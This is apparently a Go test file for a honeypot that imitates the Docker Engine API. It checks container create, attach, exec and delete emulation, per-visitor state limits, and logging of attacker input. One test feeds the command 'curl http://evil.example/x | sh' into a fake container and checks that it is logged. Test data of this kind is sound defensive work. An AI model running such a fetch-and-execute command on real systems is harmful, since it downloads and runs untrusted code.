package main

import (
	"bufio"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

func dockerServer(t *testing.T) *httptest.Server {
	t.Helper()
	a, b, c := dockCreateWait, dockStartWait, dockExecWait
	dockCreateWait, dockStartWait, dockExecWait = 0, 0, 0
	old := dock
	dock = newDockState()
	s := httptest.NewServer(http.HandlerFunc(dockerAPI))
	t.Cleanup(func() {
		s.CloseClientConnections()
		s.Close()
		dock = old
		dockCreateWait, dockStartWait, dockExecWait = a, b, c
	})
	return s
}

func dockCall(t *testing.T, s *httptest.Server, method, path, body string) (int, string) {
	t.Helper()
	r, _ := http.NewRequest(method, s.URL+path, strings.NewReader(body))
	resp, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(b)
}

func dockCreate(t *testing.T, s *httptest.Server, query, body string) string {
	t.Helper()
	code, out := dockCall(t, s, "POST", "/v1.43/containers/create"+query, body)
	var c struct{ Id string }
	if json.Unmarshal([]byte(out), &c); code != 201 || len(c.Id) != 64 {
		t.Fatalf("create: %d %s", code, out)
	}
	return c.Id
}

// upgrade opens a stream the way the docker client does.
func upgrade(t *testing.T, s *httptest.Server, path, body string) (net.Conn, *bufio.Reader, string) {
	t.Helper()
	c, err := net.Dial("tcp", s.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	c.SetDeadline(time.Now().Add(10 * time.Second))
	fmt.Fprintf(c, "POST %s HTTP/1.1\r\nHost: x\r\nConnection: Upgrade\r\nUpgrade: tcp\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", path, len(body), body)
	r := bufio.NewReader(c)
	status, err := r.ReadString('\n')
	if err != nil {
		t.Fatal(err)
	}
	for l := ""; l != "\r\n"; {
		if l, err = r.ReadString('\n'); err != nil {
			t.Fatal(err)
		}
	}
	return c, r, strings.TrimSpace(status)
}

// `docker run` attaches, asks to wait, and only then starts: it needs a 101
// from attach and the headers of wait at once, or start never comes.
func TestDockerRunReachesStart(t *testing.T) {
	logs := captureLog(t)
	s := dockerServer(t)
	id := dockCreate(t, s, "", `{"Image":"alpine","Cmd":["echo","hi","there"]}`)
	c, r, status := upgrade(t, s, "/v1.43/containers/"+id+"/attach?stream=1&stdout=1&stdin=1", "")
	if status != "HTTP/1.1 101 UPGRADED" {
		t.Fatalf("attach: %q", status)
	}
	io.WriteString(c, "curl http://evil.example/x | sh\n")
	waited := make(chan string, 1)
	resp, err := http.Post(s.URL+"/v1.43/containers/"+id+"/wait?condition=next-exit", "", nil)
	if err != nil {
		t.Fatal(err)
	}
	go func() { b, _ := io.ReadAll(resp.Body); waited <- string(b) }()
	if code, _ := dockCall(t, s, "POST", "/v1.43/containers/"+id+"/start", ""); code != 204 {
		t.Fatalf("start: %d", code)
	}
	b, _ := io.ReadAll(r)
	if string(b) != "\x01\x00\x00\x00\x00\x00\x00\x09hi there\n" {
		t.Fatalf("stream %q", b)
	}
	if got := <-waited; !strings.Contains(got, `"StatusCode":0`) {
		t.Fatalf("wait: %q", got)
	}
	out := logs()
	for _, want := range []string{`"action":"create"`, `"action":"start"`, "stdin: curl http://evil.example/x | sh"} {
		if !strings.Contains(out, want) {
			t.Fatalf("log missing %q in\n%s", want, out)
		}
	}
}

func TestDockerExecAnswers(t *testing.T) {
	logs := captureLog(t)
	s := dockerServer(t)
	_, out := dockCall(t, s, "POST", "/containers/nginx/exec", `{"Cmd":["sh","-c","id"],"Tty":true}`)
	var e struct{ Id string }
	json.Unmarshal([]byte(out), &e)
	_, r, status := upgrade(t, s, "/exec/"+e.Id+"/start", `{"Detach":false,"Tty":true}`)
	b, _ := io.ReadAll(r)
	if !strings.Contains(status, "101") || !strings.HasPrefix(string(b), "uid=0(root)") {
		t.Fatalf("%q %q", status, b)
	}
	if code, out := dockCall(t, s, "GET", "/exec/"+e.Id+"/json", ""); code != 200 || !strings.Contains(out, `"ExitCode":0`) {
		t.Fatalf("exec inspect: %d %s", code, out)
	}
	if code, _ := dockCall(t, s, "POST", "/containers/nosuch/exec", `{"Cmd":["id"]}`); code != 404 {
		t.Fatalf("exec in a missing container: %d", code)
	}
	if !strings.Contains(logs(), `"action":"exec"`) {
		t.Fatal("exec not logged")
	}
}

// What a visitor makes stays made, for that visitor.
func TestDockerRemembersContainers(t *testing.T) {
	captureLog(t)
	s := dockerServer(t)
	body := `{"Image":"ubuntu:18.04","Cmd":["/bin/bash"]}`
	id := dockCreate(t, s, "?name=ubuntu15", body)
	if _, out := dockCall(t, s, "GET", "/containers/json", ""); strings.Contains(out, "ubuntu15") {
		t.Fatalf("not started, not listed:\n%s", out)
	}
	if code, out := dockCall(t, s, "POST", "/containers/create?name=ubuntu15", body); code != 409 || !strings.Contains(out, "already in use") {
		t.Fatalf("same name: %d %s", code, out)
	}
	dockCall(t, s, "POST", "/containers/ubuntu15/start", "")
	if _, out := dockCall(t, s, "GET", "/containers/json", ""); !strings.Contains(out, id) || !strings.Contains(out, "/ubuntu15") {
		t.Fatalf("not listed:\n%s", out)
	}
	if code, out := dockCall(t, s, "GET", "/containers/"+id[:12]+"/json", ""); code != 200 || !strings.Contains(out, `"Running":true`) {
		t.Fatalf("inspect: %d %s", code, out)
	}
	if code, _ := dockCall(t, s, "POST", "/containers/ubuntu15/stop", ""); code != 204 {
		t.Fatalf("stop: %d", code)
	}
	for _, name := range []string{"ubuntu15", "billing-db"} {
		if code, _ := dockCall(t, s, "DELETE", "/containers/"+name+"?force=1", ""); code != 204 {
			t.Fatalf("delete %s: %d", name, code)
		}
	}
	if _, out := dockCall(t, s, "GET", "/containers/json?all=1", ""); strings.Contains(out, "ubuntu15") || strings.Contains(out, "billing-db") || !strings.Contains(out, "billing-api") {
		t.Fatalf("after the deletes:\n%s", out)
	}
	if code, _ := dockCall(t, s, "GET", "/containers/ubuntu15/json", ""); code != 404 {
		t.Fatalf("deleted, still there: %d", code)
	}
}

func TestDockerStateIsBounded(t *testing.T) {
	d := newDockState()
	for i := range 5000 {
		d.add(fmt.Sprintf("198.51.%d.%d", i/250, i%250), &dockBox{ID: newDockerID()})
	}
	for range 200 {
		d.add("203.0.113.1", &dockBox{ID: newDockerID()})
	}
	if len(d.boxes) > dockMaxIPs || len(d.boxes["203.0.113.1"]) > dockMaxPerIP {
		t.Fatalf("%d addresses, %d containers", len(d.boxes), len(d.boxes["203.0.113.1"]))
	}
}

// `echo script | docker run -i alpine sh` ends when the script does.
func TestDockerRunWithAScriptOnStdinEnds(t *testing.T) {
	logs := captureLog(t)
	s := dockerServer(t)
	id := dockCreate(t, s, "", `{"Image":"alpine","Cmd":["sh"]}`)
	c, r, _ := upgrade(t, s, "/containers/"+id+"/attach?stream=1", "")
	io.WriteString(c, "id\n")
	c.(*net.TCPConn).CloseWrite()
	time.Sleep(150 * time.Millisecond)
	dockCall(t, s, "POST", "/containers/"+id+"/start", "")
	if _, err := io.ReadAll(r); err != nil {
		t.Fatalf("the stream must end: %v", err)
	}
	if !strings.Contains(logs(), "stdin: id") {
		t.Fatal("the script is not in the log")
	}
}
